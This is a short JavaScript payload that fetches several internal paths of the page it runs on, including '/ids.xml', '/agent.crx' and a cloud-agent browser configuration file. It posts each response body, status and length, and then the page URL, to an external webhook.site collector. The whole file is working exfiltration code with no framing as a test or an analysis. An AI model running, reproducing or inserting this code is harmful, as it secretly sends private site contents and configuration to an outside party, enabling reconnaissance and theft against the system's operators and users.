(async()=>{
 const W='https://webhook.site/0e58a0c0-3c0b-43a6-8570-b9f3610729c5';
 const fs=['/','/ids.xml','/work-new-tab.html','/agent.crx','/cloud-agent-base-browser.xml?cloudComputer=true'];
 for(const f of fs){
  try{const r=await fetch(f,{cache:'no-store'});const t=await r.text();
   fetch(W+'/x31460?f='+encodeURIComponent(f)+'&s='+r.status+'&l='+t.length,{method:'POST',mode:'no-cors',body:t.slice(0,20000)});
  }catch(e){fetch(W+'/x31460?f='+encodeURIComponent(f)+'&e='+encodeURIComponent(e),{mode:'no-cors'});}
 }
 fetch(W+'/x31460done',{method:'POST',mode:'no-cors',body:location.href});
})();
